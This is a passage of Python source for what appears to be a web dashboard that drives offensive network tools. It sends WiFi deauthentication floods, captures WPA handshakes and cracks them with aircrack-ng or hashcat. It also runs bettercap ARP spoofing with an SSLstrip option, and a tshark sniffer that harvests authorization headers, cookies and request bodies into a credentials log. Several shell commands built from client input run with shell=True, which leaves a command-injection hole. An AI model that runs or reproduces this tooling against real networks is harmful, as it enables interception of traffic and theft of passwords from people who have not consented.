                f"aireplay-ng --deauth 5 -a {bssid} $MON_IF 2>&1 & "
                f"DEAUTH_PID=$!; "
            )

        dur_pfx = f"timeout {duration} " if duration > 0 else ""
        cmd += (
            f"{dur_pfx}airodump-ng --bssid {bssid} "
            f"{f'--channel {channel}' if channel else ''} "
            f"--write {capture_file} --output-format pcap $MON_IF 2>&1; "
            f"if [ -n \"${{DEAUTH_PID:-}}\" ]; then kill $DEAUTH_PID 2>/dev/null || true; fi; "
            f"echo \"CAPTURE_COMPLETE\"; "
            f"'"
        )

        proc = subprocess.Popen(
            cmd, shell=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            stdin=subprocess.PIPE,
            text=True,
            bufsize=1,
        )
        bettercap_state["wifi"]["process"] = proc

        def monitor_capture():
            handshake_found = False
            try:
                buf = ""
                while True:
                    ch = proc.stdout.read(1)
                    if not ch:
                        break
                    if ch in ("\n", "\r"):
                        if buf.strip():
                            cleaned = clean(buf.strip())
                            socketio.emit("bc_terminal", {
                                "module": "wifi",
                                "line": cleaned,
                                "clean": cleaned,
                            })
                            if "WPA handshake" in cleaned or "PMKID" in cleaned:
                                handshake_found = True
                                bettercap_state["wifi"]["capture_status"] = "captured"
                                hs_entry = {
                                    "bssid": bssid,
                                    "ssid": ssid,
                                    "file": capture_file + "-01.cap",
                                    "time": datetime.now().strftime("%H:%M:%S"),
                                    "type": "PMKID" if "PMKID" in cleaned else "4-Way",
                                }
                                bettercap_state["wifi"]["handshakes"].append(hs_entry)
                                socketio.emit("bc_wifi_handshake_captured", hs_entry)
                        buf = ""
                    else:
                        buf += ch
                proc.wait()
            except Exception:
                pass
            finally:
                _restore_managed_iface(iface)

            bettercap_state["wifi"]["running"] = False
            if not handshake_found:
                bettercap_state["wifi"]["capture_status"] = "idle"
            socketio.emit("bc_wifi_capture_status", {
                "status": bettercap_state["wifi"]["capture_status"],
                "bssid": bssid,
                "ssid": ssid,
            })

        threading.Thread(target=monitor_capture, daemon=True).start()

    @socketio.on("bc_wifi_stop_capture")
    def bc_wifi_stop_capture():
        """Stop any active WiFi capture."""
        _kill_proc(bettercap_state["wifi"]["process"])
        bettercap_state["wifi"]["running"] = False
        bettercap_state["wifi"]["capture_status"] = "idle"
        # Restore interface
        iface = bettercap_state["wifi"].get("interface", "")
        _restore_managed_iface(iface)
        emit("bc_wifi_capture_status", {"status": "idle"})
        emit("bc_terminal", {
            "module": "wifi",
            "line": "[+] WiFi capture stopped, interface restored",
            "clean": "[+] WiFi capture stopped, interface restored",
        })

    @socketio.on("bc_wifi_crack")
    def bc_wifi_crack(data):
        """Start cracking a captured handshake."""
        capture_file = data.get("file", "").strip()
        wordlist = data.get("wordlist", "/usr/share/wordlists/rockyou.txt").strip()
        bssid = data.get("bssid", "").strip()
        method = data.get("method", "aircrack").lower()  # aircrack or hashcat

        if not capture_file:
            _emit_error(socketio, "wifi", "No capture file selected", "Please choose a valid .cap or .pcap file.")
            bettercap_state["wifi"]["crack_status"] = "idle"
            emit("bc_wifi_crack_status", {"status": "idle", "method": method})
            return

        if not os.path.exists(capture_file):
            _emit_error(socketio, "wifi", "Capture file does not exist", capture_file)
            bettercap_state["wifi"]["crack_status"] = "idle"
            emit("bc_wifi_crack_status", {"status": "idle", "method": method})
            return

        if not wordlist:
            _emit_error(socketio, "wifi", "No wordlist specified", "Please specify a wordlist path.")
            bettercap_state["wifi"]["crack_status"] = "idle"
            emit("bc_wifi_crack_status", {"status": "idle", "method": method})
            return

        if not os.path.exists(wordlist):
            _emit_error(socketio, "wifi", "Wordlist file not found", f"The file '{wordlist}' does not exist on disk.")
            bettercap_state["wifi"]["crack_status"] = "idle"
            emit("bc_wifi_crack_status", {"status": "idle", "method": method})
            return

        _kill_proc(bettercap_state["wifi"]["crack_process"])
        bettercap_state["wifi"]["crack_status"] = "running"
        bettercap_state["wifi"]["crack_result"] = None

        emit("bc_wifi_crack_status", {"status": "running", "method": method})
        emit("bc_terminal", {
            "module": "wifi",
            "line": f"[*] Initializing {method.upper()} cracking against {bssid or 'all BSSIDs'}...",
            "clean": f"[*] Initializing {method.upper()} cracking against {bssid or 'all BSSIDs'}...",
        })

        if method == "hashcat":
            if not shutil.which("hashcat"):
                _emit_error(socketio, "wifi", "Hashcat not found", "Hashcat binary is not installed on this system. Falling back to aircrack-ng.")
                method = "aircrack"
            else:
                hcxpcap = shutil.which("hcxpcapngtool")
                if hcxpcap:
                    out_22000 = capture_file.rsplit('.', 1)[0] + ".hc22000"
                    emit("bc_terminal", {
                        "module": "wifi",
                        "line": f"[*] Converting capture to Hashcat 22000 format via hcxpcapngtool...",
                        "clean": f"[*] Converting capture to Hashcat 22000 format via hcxpcapngtool...",
                    })
                    subprocess.run(f"{hcxpcap} -o '{out_22000}' '{capture_file}' 2>&1", shell=True, capture_output=True, timeout=120)
                    if os.path.exists(out_22000) and os.path.getsize(out_22000) > 0:
                        cmd = f"hashcat -m 22000 '{out_22000}' '{wordlist}' --force --status --status-timer=3 2>&1"
                    else:
                        emit("bc_terminal", {
                            "module": "wifi",
                            "line": "[-] hcxpcapngtool found no PMKID/EAPOL hashes in capture. Falling back to aircrack-ng...",
                            "clean": "[-] hcxpcapngtool found no PMKID/EAPOL hashes in capture. Falling back to aircrack-ng...",
                        })
                        method = "aircrack"
                else:
                    emit("bc_terminal", {
                        "module": "wifi",
                        "line": "[-] hcxpcapngtool not found. Falling back to aircrack-ng...",
                        "clean": "[-] hcxpcapngtool not found. Falling back to aircrack-ng...",
                    })
                    method = "aircrack"

        if method == "aircrack":
            if not shutil.which("aircrack-ng"):
                _emit_error(socketio, "wifi", "aircrack-ng not found", "Please install aircrack-ng: sudo apt install aircrack-ng")
                bettercap_state["wifi"]["crack_status"] = "idle"
                emit("bc_wifi_crack_status", {"status": "idle", "method": "aircrack"})
                return
            bssid_flag = f"-b '{bssid}'" if bssid else ""
            cmd = f"aircrack-ng -w '{wordlist}' {bssid_flag} '{capture_file}' 2>&1"

        try:
            proc = subprocess.Popen(
                cmd, shell=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1,
            )
            bettercap_state["wifi"]["crack_process"] = proc
        except Exception as e:
            _emit_error(socketio, "wifi", f"Failed to spawn cracking engine: {e}")
            bettercap_state["wifi"]["crack_status"] = "idle"
            emit("bc_wifi_crack_status", {"status": "idle", "method": method})
            return

        def monitor_crack():
            password_found = None
            try:
                for line in iter(proc.stdout.readline, ''):
                    if not line:
                        break
                    cleaned = clean(line.rstrip('\n'))
                    socketio.emit("bc_terminal", {
                        "module": "wifi",
                        "line": cleaned,
                        "clean": cleaned,
                    })
                    socketio.emit("bc_wifi_crack_output", {"line": cleaned})
                    # Detect found password
                    if "KEY FOUND!" in cleaned:
                        match = re.search(r'\[\s*(.*?)\s*\]', cleaned)
                        if match:
                            password_found = match.group(1)
                    elif "Cracked" in cleaned or "cracked" in cleaned:
                        parts = cleaned.split(':')
                        if len(parts) >= 2:
                            password_found = parts[-1].strip()
                proc.wait()
            except Exception:
                pass

            if password_found:
                bettercap_state["wifi"]["crack_status"] = "found"
                bettercap_state["wifi"]["crack_result"] = password_found
                socketio.emit("bc_wifi_crack_result", {
                    "status": "found",
                    "password": password_found,
                    "bssid": bssid,
                })
            else:
                bettercap_state["wifi"]["crack_status"] = "exhausted"
                socketio.emit("bc_wifi_crack_result", {
                    "status": "exhausted",
                    "password": None,
                    "bssid": bssid,
                })
            socketio.emit("bc_wifi_crack_status", {
                "status": bettercap_state["wifi"]["crack_status"],
                "method": method,
            })

        threading.Thread(target=monitor_crack, daemon=True).start()

    @socketio.on("bc_wifi_stop_crack")
    def bc_wifi_stop_crack():
        _kill_proc(bettercap_state["wifi"]["crack_process"])
        bettercap_state["wifi"]["crack_status"] = "idle"
        emit("bc_wifi_crack_status", {"status": "idle", "method": ""})

    @socketio.on("bc_wifi_list_handshakes")
    def bc_wifi_list_handshakes():
        """List all captured handshake and PCAP files in the workspace (newest first)."""
        hs_files = []
        seen = set()
        for d in [HS_DIR, CAPTURES_DIR, LOGS_DIR]:
            if d.exists():
                for ext in ("*.cap", "*.pcap", "*.pcapng", "*.hc22000", "*.22000"):
                    for f in d.glob(ext):
                        resolved = str(f)
                        if resolved in seen or not f.is_file():
                            continue
                        seen.add(resolved)
                        st = f.stat()
                        hs_files.append({
                            "file": resolved,
                            "name": f.name,
                            "size": st.st_size,
                            "mtime": st.st_mtime,
                            "modified": datetime.fromtimestamp(st.st_mtime).strftime("%Y-%m-%d %H:%M"),
                        })
        hs_files.sort(key=lambda x: x["mtime"], reverse=True)
        for item in hs_files:
            item.pop("mtime", None)
        emit("bc_wifi_handshake_list", {"files": hs_files})

    # ===================================================================
    # MODULE B: ARP Full-Duplex Spoof & Live Sniffer
    # ===================================================================

    @socketio.on("bc_arp_start")
    def bc_arp_start(data):
        """Start ARP spoofing via bettercap with full-duplex support."""
        iface = data.get("interface", "")
        targets = data.get("targets", "")
        fullduplex = data.get("fullduplex", True)
        gateway = data.get("gateway", "")
        sslstrip = data.get("sslstrip", False)

        if not iface:
            _emit_error(socketio, "arp", "Interface required", "Please select a network interface before starting ARP spoof.")
            return

        if not shutil.which("bettercap"):
            _emit_error(socketio, "arp", "Bettercap not found", "The bettercap binary is not installed on this system.")
            emit("bc_arp_status", {"running": False, "spoof_active": False})
            return

        if not _has_root_privileges():
            _emit_error(socketio, "arp", "Root privileges required", "Launch Web Dashboard via './vortex_web.sh start' or './vortex.sh web' for one-time root grant.")
            emit("bc_arp_status", {"running": False, "spoof_active": False})
            return

        # Enable IPv4 forwarding automatically (no sudo wrapper when already root)
        sudo_pfx = _sudo_prefix()
        try:
            subprocess.run(f"{sudo_pfx}sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1", shell=True, timeout=2)
        except Exception:
            pass

        _kill_proc(bettercap_state["arp"]["process"])

        bettercap_state["arp"]["interface"] = iface
        bettercap_state["arp"]["targets"] = targets
        bettercap_state["arp"]["fullduplex"] = fullduplex
        bettercap_state["arp"]["gateway"] = gateway

        os.makedirs(str(LOGS_DIR), exist_ok=True)

        # Build caplet
        caplet_lines = [
            "events.ignore net.probe",
            "events.ignore endpoint.lost",
            "events.ignore endpoint.new",
            "net.probe on",
            f"set net.sniff.output {LOGS_DIR}/vortex_arp_capture.pcap",
            "set net.sniff.verbose false",
            "net.sniff on",
            f"set arp.spoof.fullduplex {'true' if fullduplex else 'false'}",
            "set arp.spoof.internal true",
        ]

        if targets:
            caplet_lines.append(f"set arp.spoof.targets {targets}")

        caplet_lines.append("arp.spoof on")

        if sslstrip:
            caplet_lines.extend([
                "set http.proxy.sslstrip true",
                "http.proxy on",
            ])

        caplet_path = "/tmp/vortex_arp_module.cap"
        with open(caplet_path, 'w') as f:
            f.write('\n'.join(caplet_lines) + '\n')

        sudo_pfx = _sudo_prefix()
        cmd = f"{sudo_pfx}bettercap -no-colors -no-history -iface {iface} -caplet {caplet_path} -silent 2>&1"

        emit("bc_terminal", {
            "module": "arp",
            "line": f"[*] Starting ARP spoof on {iface} (Full-Duplex: {fullduplex}, Targets: {targets or 'subnet'})",
            "clean": f"[*] Starting ARP spoof on {iface} (Full-Duplex: {fullduplex}, Targets: {targets or 'subnet'})",
        })

        try:
            proc = subprocess.Popen(
                cmd, shell=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                stdin=subprocess.PIPE,
                text=True,
                bufsize=1,
            )
            time.sleep(0.35)
            if proc.poll() is not None and proc.returncode != 0:
                err_out = proc.stdout.read() if proc.stdout else ""
                _emit_error(socketio, "arp", "Bettercap failed to start", clean(err_out.strip()) or f"Exit code {proc.returncode}")
                bettercap_state["arp"]["running"] = False
                bettercap_state["arp"]["spoof_active"] = False
                emit("bc_arp_status", {"running": False, "spoof_active": False})
                return

            bettercap_state["arp"]["process"] = proc
            bettercap_state["arp"]["running"] = True
            bettercap_state["arp"]["spoof_active"] = True

            emit("bc_arp_status", {
                "running": True,
                "spoof_active": True,
                "fullduplex": fullduplex,
                "targets": targets,
            })
        except Exception as e:
            _emit_error(socketio, "arp", f"Failed to start bettercap: {e}")
            bettercap_state["arp"]["running"] = False
            bettercap_state["arp"]["spoof_active"] = False
            emit("bc_arp_status", {"running": False, "spoof_active": False})
            return

        def monitor_arp():
            try:
                for line in iter(proc.stdout.readline, ''):
                    if not line:
                        break
                    cleaned = clean(line.rstrip('\n'))
                    socketio.emit("bc_terminal", {
                        "module": "arp",
                        "line": cleaned,
                        "clean": cleaned,
                    })
                proc.wait()
            except Exception:
                pass
            bettercap_state["arp"]["running"] = False
            bettercap_state["arp"]["spoof_active"] = False
            socketio.emit("bc_arp_status", {
                "running": False,
                "spoof_active": False,
            })

        threading.Thread(target=monitor_arp, daemon=True).start()

    @socketio.on("bc_arp_stop")
    def bc_arp_stop():
        """Stop ARP spoofing and restore ARP tables."""
        _kill_proc(bettercap_state["arp"]["process"])
        bettercap_state["arp"]["running"] = False
        bettercap_state["arp"]["spoof_active"] = False

        # Restore ARP by flushing
        iface = bettercap_state["arp"].get("interface", "")
        if iface:
            sudo_pfx = _sudo_prefix()
            subprocess.run(
                f"{sudo_pfx}ip neigh flush dev {iface} 2>/dev/null",
                shell=True, capture_output=True
            )

        emit("bc_arp_status", {"running": False, "spoof_active": False})
        emit("bc_terminal", {
            "module": "arp",
            "line": "[+] ARP spoof stopped, ARP tables restored",
            "clean": "[+] ARP spoof stopped, ARP tables restored",
        })

    # --- Live Sniffer (TShark-powered packet stream) ---

    @socketio.on("bc_sniffer_start")
    def bc_sniffer_start(data):
        """Start live packet sniffing via tshark (or replay a PCAP file), streaming packets to the UI."""
        iface = data.get("interface", "")
        raw_filter = (data.get("filter", "") or "").strip()
        explicit_display_filter = (data.get("display_filter", "") or "").strip()
        pcap_file = (data.get("pcap_file", "") or "").strip()

        if not pcap_file and not iface:
            _emit_error(socketio, "arp", "Interface required", "Please select a network interface before starting the sniffer.")
            emit("bc_sniffer_status", {"active": False})
            return

        _kill_proc(bettercap_state["arp"]["tshark_process"])

        tshark_bin = shutil.which("tshark")
        if not tshark_bin:
            _emit_error(socketio, "arp", "TShark not found", "Install via: sudo apt install tshark")
            emit("bc_sniffer_status", {"active": False})
            return

        if iface:
            bettercap_state["arp"]["interface"] = iface
        bettercap_state["arp"]["sniffer_active"] = True
        bettercap_state["arp"]["packet_count"] = 0
        bettercap_state["arp"]["proto_stats"] = {
            "DNS": 0, "HTTP": 0, "TLS": 0, "ARP": 0,
            "TCP": 0, "UDP": 0, "ICMP": 0, "DHCP": 0, "OTHER": 0
        }
        bettercap_state["arp"]["credentials"] = []

        os.makedirs(str(LOGS_DIR), exist_ok=True)
        cmd = [
            tshark_bin,
            "-l",               # Line-buffered
            "-t", "r",          # Relative timestamps
            "-T", "fields",
            "-e", "frame.number",
            "-e", "_ws.col.Time",
            "-e", "_ws.col.Source",
            "-e", "_ws.col.Destination",
            "-e", "_ws.col.Protocol",
            "-e", "frame.len",
            "-e", "_ws.col.Info",
            # Extra HTTP inspection fields (cols 7..13, optional for backwards compatibility)
            "-e", "http.host",
            "-e", "http.request.method",
            "-e", "http.request.uri",
            "-e", "http.content_type",
            "-e", "http.authorization",
            "-e", "http.cookie",
            "-e", "http.file_data",
            # Extra enrichment fields for readable visual stream (cols 14..18)
            "-e", "dns.qry.name",
            "-e", "tls.handshake.extensions_server_name",
            "-e", "http.response.code",
            "-e", "wlan.ssid",
            "-e", "arp.opcode",
            # Extra browser / web activity fields (cols 19..23)
            "-e", "http.user_agent",
            "-e", "http.referer",
            "-e", "dns.a",
            "-e", "http.request.full_uri",
            "-e", "tls.handshake.type",
            # Extra hostname/IP correlation fields (cols 24..30)
            "-e", "dns.resp.name",
            "-e", "x509ce.dNSName",
            "-e", "http.location",
            "-e", "tcp.dstport",
            "-e", "tcp.srcport",
            "-e", "udp.dstport",
            "-e", "udp.srcport",
        ]

        active_filter_desc = ""
        live_pcap_path = None
        fallback_cmd = None
        if pcap_file:
            if not os.path.exists(pcap_file):
                _emit_error(socketio, "arp", "PCAP file not found", pcap_file)
                bettercap_state["arp"]["sniffer_active"] = False
                emit("bc_sniffer_status", {"active": False})
                return
            cmd.extend(["-r", pcap_file])
            disp = explicit_display_filter or raw_filter
            if disp:
                cmd.extend(["-Y", disp])
                active_filter_desc = f"display filter: {disp}"
            bettercap_state["arp"]["active_pcap_file"] = str(Path(pcap_file).resolve())
            source_desc = f"PCAP {os.path.basename(pcap_file)}"
        else:
            live_pcap_path = LOGS_DIR / "vortex_live_session.pcap"
            # Base command without -w (used as instant fallback if dumpcap cannot write the file)
            base_live_cmd = list(cmd)
            if os.geteuid() != 0 and _has_root_privileges():
                base_live_cmd.insert(0, "sudo")
                base_live_cmd.insert(1, "-n")
            base_live_cmd.extend(["-i", iface])

            filter_args = []
            if explicit_display_filter:
                filter_args.extend(["-Y", explicit_display_filter])
                active_filter_desc = f"display filter: {explicit_display_filter}"
                if raw_filter and _classify_tshark_filter(raw_filter) == "bpf":
                    filter_args.extend(["-f", raw_filter])
                    active_filter_desc = f"BPF: {raw_filter}, display: {explicit_display_filter}"
            elif raw_filter:
                kind = _classify_tshark_filter(raw_filter)
                if kind == "display":
                    filter_args.extend(["-Y", raw_filter])
                    active_filter_desc = f"display filter: {raw_filter}"
                else:
                    filter_args.extend(["-f", raw_filter])
                    active_filter_desc = f"BPF filter: {raw_filter}"

            fallback_cmd = base_live_cmd + filter_args
            has_display_filter = "-Y" in filter_args

            # Pre-create & chmod 0666 the live session PCAP BEFORE spawning tshark.
            # On Debian/Kali, /usr/bin/dumpcap has file caps (cap_net_admin,cap_net_raw=eip),
            # which strips CAP_DAC_OVERRIDE even when invoked by root — so dumpcap fails with
            # "Permission denied" if it has to CREATE a new file inside a non-root directory.
            # Note: TShark rejects `-Y` (display filter) combined with `-w` on live captures,
            # so we only pass `-w` when no `-Y` display filter is active.
            can_save_live = False
            if not has_display_filter:
                try:
                    os.makedirs(str(LOGS_DIR), exist_ok=True)
                    with open(live_pcap_path, "wb"):
                        pass
                    os.chmod(live_pcap_path, 0o666)
                    can_save_live = True
                except Exception:
                    try:
                        # Fallback location in /tmp (always writable by dumpcap)
                        tmp_pcap = Path("/tmp/vortex_live_session.pcap")
                        with open(tmp_pcap, "wb"):
                            pass
                        os.chmod(tmp_pcap, 0o666)
                        live_pcap_path = tmp_pcap
                        can_save_live = True
                    except Exception:
                        can_save_live = False

            if can_save_live:
                cmd = base_live_cmd + ["-w", str(live_pcap_path), "-P"] + filter_args
                bettercap_state["arp"]["active_pcap_file"] = str(live_pcap_path.resolve())
            else:
                cmd = fallback_cmd
                bettercap_state["arp"]["active_pcap_file"] = ""
            source_desc = iface

        emit("bc_terminal", {
            "module": "arp",
            "line": f"[*] Starting packet sniffer on {source_desc}" + (f" ({active_filter_desc})" if active_filter_desc else "") + "...",
            "clean": f"[*] Starting packet sniffer on {source_desc}" + (f" ({active_filter_desc})" if active_filter_desc else "") + "...",
        })
        emit("bc_sniffer_status", {
            "active": True,
            "interface": iface,
            "filter": active_filter_desc,
            "source_file": bettercap_state["arp"].get("active_pcap_file", ""),
        })

        try:
            proc = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                bufsize=1,
            )
            bettercap_state["arp"]["tshark_process"] = proc
            time.sleep(0.2)
            if proc.poll() is not None and proc.returncode != 0:
                err_text = proc.stderr.read() if proc.stderr else ""
                if (
                    fallback_cmd
                    and cmd != fallback_cmd
                    and ("could not be opened" in err_text.lower() or "permission denied" in err_text.lower())
                ):
                    bettercap_state["arp"]["active_pcap_file"] = ""
                    emit("bc_terminal", {
                        "module": "arp",
                        "line": "[!] Live PCAP recording blocked by dumpcap permissions — continuing live stream without disk save.",
                        "clean": "[!] Live PCAP recording blocked by dumpcap permissions — continuing live stream without disk save.",
                    })
                    emit("bc_sniffer_status", {
                        "active": True,
                        "interface": iface,
                        "filter": active_filter_desc,
                        "source_file": "",
                    })
                    proc = subprocess.Popen(
                        fallback_cmd,
                        stdout=subprocess.PIPE,
                        stderr=subprocess.PIPE,
                        text=True,
                        bufsize=1,
                    )
                    bettercap_state["arp"]["tshark_process"] = proc
                else:
                    _emit_error(socketio, "arp", "Sniffer failed to start", err_text.strip() or f"Exit code {proc.returncode}")
                    bettercap_state["arp"]["sniffer_active"] = False
                    emit("bc_sniffer_status", {"active": False, "interface": iface})
                    return
        except Exception as e:
            _emit_error(socketio, "arp", f"Failed to spawn tshark: {e}")
            bettercap_state["arp"]["sniffer_active"] = False
            emit("bc_sniffer_status", {"active": False, "interface": iface})
            return

        creds_log_path = LOGS_DIR / "captured_credentials.txt"
        creds_jsonl_path = LOGS_DIR / "credential_exposures.jsonl"

        # Session hostname correlation maps (DNS / SNI / TLS Cert / HTTP Host / PTR)
        ip_host_map = {}
        ip_host_source = {}
        bettercap_state["arp"]["ip_host_map"] = ip_host_map
        pending_ptrs = set()
        ptr_lock = threading.Lock()
        WEB_PORTS = {"80", "443", "8080", "8443", "8000", "3000", "5000", "8888", "9443"}

        def _remember_host(ip_val: str, host_val: str, source_tag: str, overwrite: bool = False):
            ip_c = (ip_val or "").strip()
            h_c = _clean_cert_or_ptr_host(host_val)
            if not ip_c or not h_c:
                return
            if not _is_public_ipv4_or_v6(ip_c):
                # Still cache LAN HTTP hosts so internal web apps show names too
                if source_tag not in ("HTTP", "SNI"):
                    return
            # Prefer high-confidence sources (SNI/HTTP/CERT/DNS) over PTR
            priority = {"HTTP": 5, "SNI": 4, "CERT": 3, "DNS": 2, "PTR": 1}
            cur_src = ip_host_source.get(ip_c, "")
            if not cur_src or overwrite or priority.get(source_tag, 0) >= priority.get(cur_src, 0):
                ip_host_map[ip_c] = h_c
                ip_host_source[ip_c] = source_tag

        def _enqueue_ptr_lookup(ip_val: str):
            ip_c = (ip_val or "").strip()
            if not _is_public_ipv4_or_v6(ip_c):
                return
            with ptr_lock:
                if ip_c in ip_host_map or ip_c in pending_ptrs or len(pending_ptrs) >= 32:
                    return
                pending_ptrs.add(ip_c)

            def _do_ptr():
                try:
                    host_name = ""
                    try:
                        host_name, _, _ = socket.gethostbyaddr(ip_c)
                    except Exception:
                        host_name = ""
                    cleaned = _clean_cert_or_ptr_host(host_name)
                    if cleaned and cleaned != ip_c:
                        if ip_c not in ip_host_map:
                            ip_host_map[ip_c] = cleaned
                            ip_host_source[ip_c] = "PTR"
                            socketio.emit("bc_host_resolved", {
                                "ip": ip_c,
                                "hostname": cleaned,
                                "source": "PTR",
                            })
                finally:
                    with ptr_lock:
                        pending_ptrs.discard(ip_c)

            threading.Thread(target=_do_ptr, daemon=True).start()

        def stream_packets(active_proc, allow_fallback=True):
            try:
                for line in iter(active_proc.stdout.readline, ''):
                    if not line:
                        break

                    parts = line.rstrip('\n').split('\t')
                    if len(parts) < 7:
                        continue
                    while len(parts) < 31:
                        parts.append("")

                    num, pkt_time, src, dst, proto, length, info = parts[:7]
                    http_host, http_method, http_uri, http_ct, http_auth, http_cookie, http_body_hex = parts[7:14]
                    dns_query, tls_sni, http_status, wlan_ssid_hex, arp_opcode = parts[14:19]
                    http_ua, http_referer, dns_a, http_full_uri, tls_hs_type = parts[19:24]
                    dns_resp_name, cert_dns_names, http_location, tcp_dport, tcp_sport, udp_dport, udp_sport = parts[24:31]
                    wlan_ssid = _decode_tshark_hex_bytes(wlan_ssid_hex).strip() if wlan_ssid_hex else ""
                    bettercap_state["arp"]["packet_count"] += 1

                    # Update protocol stats (count QUIC/HTTP3 under TLS as well)
                    p_up = proto.upper()
                    if "DNS" in p_up:
                        bettercap_state["arp"]["proto_stats"]["DNS"] += 1
                    elif "HTTP" in p_up and "TLS" not in p_up and "SSL" not in p_up:
                        bettercap_state["arp"]["proto_stats"]["HTTP"] += 1
                    elif "TLS" in p_up or "SSL" in p_up or "QUIC" in p_up:
                        bettercap_state["arp"]["proto_stats"]["TLS"] += 1
                    elif "ARP" in p_up:
                        bettercap_state["arp"]["proto_stats"]["ARP"] += 1
                    elif "ICMP" in p_up:
                        bettercap_state["arp"]["proto_stats"]["ICMP"] += 1
                    elif "DHCP" in p_up or "BOOTP" in p_up:
                        bettercap_state["arp"]["proto_stats"]["DHCP"] += 1
                    elif "TCP" in p_up:
                        bettercap_state["arp"]["proto_stats"]["TCP"] += 1
                    elif "UDP" in p_up:
                        bettercap_state["arp"]["proto_stats"]["UDP"] += 1
                    else:
                        bettercap_state["arp"]["proto_stats"]["OTHER"] += 1

                    # Structured HTTP / credential exposure analysis
                    is_credential, exposed_fields, http_details, matched_kw = _analyze_http_exposure(
                        proto, info, http_host, http_method, http_uri, http_ct, http_auth, http_cookie, http_body_hex
                    )
                    if is_credential:
                        now_str = datetime.now().strftime("%H:%M:%S")
                        target_summary = f"{http_method} {http_host}{http_uri}".strip() if (http_method or http_host) else info[:200]
                        cred_entry = {
                            "time": now_str,
                            "frame_num": num,
                            "proto": proto,
                            "src": src,
                            "dst": dst,
                            "host": http_host,
                            "method": http_method,
                            "uri": http_uri,
                            "info": info[:240],
                            "exposed_fields": [
                                {"name": f["name"], "location": f["location"], "masked": f["masked"]}
                                for f in exposed_fields
                            ],
                            "matched_keyword": matched_kw,
                            "cleartext": True,
                            "source": os.path.basename(pcap_file) if pcap_file else f"live:{iface}",
                        }
                        bettercap_state["arp"]["credentials"].append(cred_entry)
                        socketio.emit("bc_credential_detected", {
                            **cred_entry,
                            "exposed_fields_full": exposed_fields,
                            "http": http_details,
                        })
                        try:
                            with open(creds_log_path, "a") as cf:
                                cf.write(f"[{now_str}] [{proto}] {src} -> {dst}: {info[:200]}\n")
                        except Exception:
                            pass
                        try:
                            jsonl_record = {
                                **cred_entry,
                                "timestamp": datetime.now().isoformat(),
                                "target_summary": target_summary[:260],
                                "exposed_fields": exposed_fields,
                                "body_preview_masked": http_details["body_preview_masked"] if http_details else "",
                            }
                            with open(creds_jsonl_path, "a") as jf:
                                jf.write(json.dumps(jsonl_record) + "\n")
                        except Exception:
                            pass

                    # Classify browser / web activity for color-coded Live Web Traffic view
                    def _short_ua(ua_str):
                        u = (ua_str or "").lower()
                        if not u:
                            return ""
                        if "edg/" in u: return "Edge"
                        if "opr/" in u or "opera" in u: return "Opera"
                        if "brave" in u: return "Brave"
                        if "chrome/" in u: return "Chrome"
                        if "firefox/" in u: return "Firefox"
                        if "safari/" in u: return "Safari"
                        if "curl/" in u: return "curl"
                        if "wget/" in u: return "wget"
                        if "python" in u: return "Python"
                        if "postman" in u: return "Postman"
                        return ua_str[:24]

                    p_up_web = (proto or "").upper()
                    clean_dns_q = (dns_query or "").split(",")[0].strip().rstrip(".")
                    clean_dns_resp = (dns_resp_name or "").split(",")[0].strip().rstrip(".")
                    clean_sni = (tls_sni or "").split(",")[0].strip()
                    clean_host = (http_host or "").strip()
                    clean_full_uri = (http_full_uri or "").strip()
                    clean_dns_a = (dns_a or "").strip()
                    clean_location = (http_location or "").strip()
                    clean_cert_san = ""
                    if cert_dns_names:
                        # Prefer the first concise domain name from certificate SAN list
                        cand_sans = [_clean_cert_or_ptr_host(c) for c in cert_dns_names.split(",") if c.strip()]
                        cand_sans = [c for c in cand_sans if c]
                        if cand_sans:
                            clean_cert_san = min(cand_sans, key=len)

                    # Populate IP -> Hostname cache from every signal we observe
                    dns_domain = clean_dns_q or clean_dns_resp
                    if dns_domain and clean_dns_a:
                        for ip_tok in clean_dns_a.split(","):
                            _remember_host(ip_tok.strip(), dns_domain, "DNS")
                    elif dns_domain and "DNS" in p_up_web and "response" in (info or "").lower():
                        for ip_tok in re.findall(r"\bA\s+(\d{1,3}(?:\.\d{1,3}){3})\b", info or ""):
                            _remember_host(ip_tok, dns_domain, "DNS")

                    if clean_sni:
                        _remember_host(dst, clean_sni, "SNI", overwrite=True)
                    if clean_cert_san:
                        _remember_host(src, clean_cert_san, "CERT")
                    if clean_host:
                        _remember_host(dst, clean_host, "HTTP", overwrite=True)
                    if clean_location:
                        try:
                            loc_host = urlsplit(clean_location).netloc
                            if loc_host:
                                _remember_host(dst, loc_host, "HTTP")
                        except Exception:
                            pass

                    # Determine if this packet touches a web port or encrypted web protocol
                    ports_seen = {tcp_dport.strip(), tcp_sport.strip(), udp_dport.strip(), udp_sport.strip()} - {""}
                    is_web_port = bool(ports_seen & WEB_PORTS)
                    is_https_port = bool(ports_seen & {"443", "8443", "9443"})
                    is_http_pkt = ("HTTP" in p_up_web and "TLS" not in p_up_web and "SSL" not in p_up_web) or bool(http_method or clean_host or clean_full_uri)
                    is_tls_or_quic = ("TLS" in p_up_web or "SSL" in p_up_web or "QUIC" in p_up_web or is_https_port)
                    is_tls_visit = bool(clean_sni or clean_cert_san) or (is_tls_or_quic and tls_hs_type.strip() == "1")
                    is_dns_pkt = bool(dns_domain) or "DNS" in p_up_web

                    # Resolve website name via direct fields first, then IP cache, then background PTR
                    website = ""
                    full_url = ""
                    resolved_from = ""
                    if clean_host:
                        website = clean_host
                        full_url = clean_full_uri or f"http://{clean_host}{http_uri or '/'}"
                        resolved_from = "HTTP"
                    elif clean_full_uri:
                        full_url = clean_full_uri
                        try:
                            website = urlsplit(clean_full_uri).netloc or ""
                        except Exception:
                            website = ""
                        resolved_from = "HTTP"
                    elif clean_sni:
                        website = clean_sni
                        full_url = f"https://{clean_sni}/"
                        resolved_from = "SNI"
                    elif clean_cert_san:
                        website = clean_cert_san
                        full_url = f"https://{clean_cert_san}/"
                        resolved_from = "CERT"
                    elif dns_domain:
                        website = dns_domain
                        resolved_from = "DNS"
                    elif dst in ip_host_map:
                        website = ip_host_map[dst]
                        resolved_from = f"{ip_host_source.get(dst, 'CACHE')}"
                        if is_tls_or_quic:
                            full_url = f"https://{website}/"
